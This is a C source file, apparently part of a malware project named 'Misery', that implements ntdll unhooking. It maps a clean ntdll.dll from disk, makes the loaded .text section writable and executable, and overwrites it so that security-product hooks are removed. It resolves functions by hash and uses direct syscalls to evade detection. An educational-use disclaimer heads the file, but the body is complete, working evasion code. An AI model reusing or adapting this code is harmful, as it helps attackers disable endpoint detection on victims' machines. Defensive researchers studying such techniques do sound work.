/*Author: Jahanzaib Ashraf Mir
Kashmir
CSE GRAD W/S in Cybersecurity
Malware Researcher | Cybersecurity Engineer | Hacker
Copyright © 2026. All Rights Reserved.

This educational script and software is designed
strictly for academic research and defensive analysis.
No part of this script may be reproduced, published, distributed, modified,
sold, rebranded, or executed on any unauthorized systems, networks, or servers,
by any means or in any form, without prior written permission of the copyright owner.

Unauthorized use, deployment, or duplication is strictly prohibited and may result
in severe legal action under applicable copyright and computer crime statutes.

THIS SOFTWARE IS PROVIDED "AS IS" FOR EDUCATIONAL PURPOSES ONLY.
The author assumes zero liability and no responsibility for any misuse, damage,
data loss, or illegal activity resulting from the execution of this code.
Execution against non-consenting target systems is strictly illegal.*/

#include "defense_unhook.h"
#include "ncrypt/resolver.h"
#include "ncrypt/syscall.h"
#include "misery_config.h"
#include <string.h>


#define UH_OBJ_CASE_INSENSITIVE   0x00000040L
#define UH_FILE_READ_DATA          0x00000001
#define UH_FILE_READ_ATTRIB        0x00000080
#define UH_SYNCHRONIZE             0x00100000
#define UH_FILE_SHARE_READ         0x00000001
#define UH_FILE_SYNC_IO_NONALERT   0x00000020
#define UH_SEC_IMAGE               0x01000000
#define UH_SECTION_ALL_ACCESS      0x000F
#define UH_CURRENT_PROCESS         ((HANDLE)(LONG_PTR)-1)


typedef struct {
    USHORT Length;
    USHORT MaximumLength;
    PWSTR  Buffer;
} UH_UNICODE_STRING;

typedef struct {
    ULONG              Length;
    HANDLE             RootDirectory;
    UH_UNICODE_STRING *ObjectName;
    ULONG              Attributes;
    PVOID              SecurityDescriptor;
    PVOID              SecurityQualityOfService;
} UH_OBJECT_ATTRIBUTES;

typedef struct {
    union {
        NTSTATUS  Status;
        PVOID     Pointer;
    };
    ULONG_PTR Information;
} UH_IO_STATUS_BLOCK;


typedef NTSTATUS (NTAPI *tNtOpenFile)(
    PHANDLE, ACCESS_MASK, PVOID, PVOID, ULONG, ULONG);

typedef NTSTATUS (NTAPI *tNtCreateSection)(
    PHANDLE, ACCESS_MASK, PVOID, PLARGE_INTEGER, ULONG, ULONG, HANDLE);

typedef NTSTATUS (NTAPI *tNtMapViewOfSection)(
    HANDLE, HANDLE, PVOID*, ULONG_PTR, SIZE_T,
    PLARGE_INTEGER, PSIZE_T, ULONG, ULONG, ULONG);

typedef NTSTATUS (NTAPI *tNtUnmapViewOfSection)(HANDLE, PVOID);

typedef NTSTATUS (NTAPI *tNtProtectVirtualMemory)(
    HANDLE, PVOID*, PSIZE_T, ULONG, PULONG);

typedef NTSTATUS (NTAPI *tNtClose)(HANDLE);


#define UH_DOS_MAGIC  0x5A4D
#define UH_PE_MAGIC   0x00004550

static bool UhFindTextSection(BYTE *base, DWORD *rva, DWORD *size) {
    if (*(WORD *)base != UH_DOS_MAGIC)
        return false;

    DWORD peOff = *(DWORD *)(base + 0x3C);
    if (*(DWORD *)(base + peOff) != UH_PE_MAGIC)
        return false;

    WORD numSections = *(WORD *)(base + peOff + 6);
    WORD optSize     = *(WORD *)(base + peOff + 20);
    BYTE *secHdr     = base + peOff + 24 + optSize;

    for (WORD i = 0; i < numSections; i++, secHdr += 40) {
        if (secHdr[0] == '.' && secHdr[1] == 't' && secHdr[2] == 'e' &&
            secHdr[3] == 'x' && secHdr[4] == 't') {
            *rva  = *(DWORD *)(secHdr + 12);
            *size = *(DWORD *)(secHdr + 8);
            return true;
        }
    }
    return false;
}


bool DefenseUnhookNtdll(void) {
    if (!g_rslr_ntdll) {
        MiseryLog(MISERY_LOG_WARN, "Unhook: resolver not initialized");
        return false;
    }


    #define UH_PICK(hash, sysc_fn, type) \
        (SyscIsAvailable(hash) ? (type)(void *)(sysc_fn) \
                               : (type)(void *)RslrResolve(H_MOD_NTDLL, hash))

    tNtOpenFile             pOpen      = UH_PICK(H_FN_NTOPENFILE,            SyscNtOpenFile,              tNtOpenFile);
    tNtCreateSection        pCreateSec = UH_PICK(H_FN_NTCREATESECTION,       SyscNtCreateSection,         tNtCreateSection);
    tNtMapViewOfSection     pMapView   = UH_PICK(H_FN_NTMAPVIEWOFSECTION,    SyscNtMapViewOfSection,      tNtMapViewOfSection);
    tNtUnmapViewOfSection   pUnmap     = UH_PICK(H_FN_NTUNMAPVIEWOFSECTION,  SyscNtUnmapViewOfSection,    tNtUnmapViewOfSection);
    tNtProtectVirtualMemory pProtect   = UH_PICK(H_FN_NTPROTECTVIRTUALMEMORY,SyscNtProtectVirtualMemory,  tNtProtectVirtualMemory);
    tNtClose                pClose     = UH_PICK(H_FN_NTCLOSE,               SyscNtClose,                 tNtClose);

    #undef UH_PICK

    if (!pOpen || !pCreateSec || !pMapView || !pUnmap || !pProtect || !pClose) {
        MiseryLog(MISERY_LOG_WARN, "Unhook: cannot resolve required Nt functions");
        return false;
    }

    bool    result   = false;
    HANDLE  hFile    = NULL;
    HANDLE  hSection = NULL;
    PVOID   cleanBase = NULL;
    SIZE_T  viewSize  = 0;


    WCHAR ntdllPath[] = L"\\??\\C:\\Windows\\System32\\ntdll.dll";

    UH_UNICODE_STRING uPath;
    uPath.Length        = sizeof(ntdllPath) - sizeof(WCHAR);
    uPath.MaximumLength = sizeof(ntdllPath);
    uPath.Buffer        = ntdllPath;

    UH_OBJECT_ATTRIBUTES oa;
    memset(&oa, 0, sizeof(oa));
    oa.Length     = sizeof(oa);
    oa.ObjectName = &uPath;
    oa.Attributes = UH_OBJ_CASE_INSENSITIVE;

    UH_IO_STATUS_BLOCK iosb;
    memset(&iosb, 0, sizeof(iosb));

    NTSTATUS status = pOpen(
        &hFile,
        UH_FILE_READ_DATA | UH_FILE_READ_ATTRIB | UH_SYNCHRONIZE,
        &oa, &iosb,
        UH_FILE_SHARE_READ,
        UH_FILE_SYNC_IO_NONALERT);

    if (status != 0 || !hFile) {
        MiseryLog(MISERY_LOG_WARN, "Unhook: NtOpenFile failed (0x%08lX)", status);
        goto cleanup;
    }


    status = pCreateSec(
        &hSection, UH_SECTION_ALL_ACCESS,
        NULL, NULL,
        PAGE_READONLY, UH_SEC_IMAGE,
        hFile);

    if (status != 0 || !hSection) {
        MiseryLog(MISERY_LOG_WARN, "Unhook: NtCreateSection failed (0x%08lX)", status);
        goto cleanup;
    }


    status = pMapView(
        hSection, UH_CURRENT_PROCESS,
        &cleanBase, 0, 0,
        NULL, &viewSize,
        1,  /* ViewShare */
        0,  /* AllocationType */
        PAGE_READONLY);

    if (status != 0 || !cleanBase) {
        MiseryLog(MISERY_LOG_WARN, "Unhook: NtMapViewOfSection failed (0x%08lX)", status);
        goto cleanup;
    }


    DWORD loadedRva, loadedSize;
    if (!UhFindTextSection((BYTE *)g_rslr_ntdll, &loadedRva, &loadedSize)) {
        MiseryLog(MISERY_LOG_WARN, "Unhook: .text not found in loaded ntdll");
        goto cleanup;
    }

    DWORD cleanRva, cleanSize;
    if (!UhFindTextSection((BYTE *)cleanBase, &cleanRva, &cleanSize)) {
        MiseryLog(MISERY_LOG_WARN, "Unhook: .text not found in clean ntdll");
        goto cleanup;
    }

    if (loadedRva != cleanRva) {
        MiseryLog(MISERY_LOG_WARN, "Unhook: .text RVA mismatch (0x%lX vs 0x%lX)",
                  loadedRva, cleanRva);
        goto cleanup;
    }

    DWORD copySize = (loadedSize < cleanSize) ? loadedSize : cleanSize;

    BYTE *loadedText = (BYTE *)g_rslr_ntdll + loadedRva;
    BYTE *cleanText  = (BYTE *)cleanBase    + cleanRva;


    PVOID  protBase = (PVOID)loadedText;
    SIZE_T protSize = copySize;
    ULONG  oldProt  = 0;

    status = pProtect(UH_CURRENT_PROCESS, &protBase, &protSize,
                      PAGE_EXECUTE_READWRITE, &oldProt);
    if (status != 0) {
        MiseryLog(MISERY_LOG_WARN, "Unhook: NtProtectVirtualMemory RWX failed (0x%08lX)",
                  status);
        goto cleanup;
    }

    memcpy(loadedText, cleanText, copySize);

    pProtect(UH_CURRENT_PROCESS, &protBase, &protSize, oldProt, &oldProt);

    MiseryLog(MISERY_LOG_INFO, "Unhook: restored %lu bytes of ntdll .text at RVA 0x%lX",
              copySize, loadedRva);
    result = true;

cleanup:
    if (cleanBase) pUnmap(UH_CURRENT_PROCESS, cleanBase);
    if (hSection)  pClose(hSection);
    if (hFile)     pClose(hFile);
    return result;
}
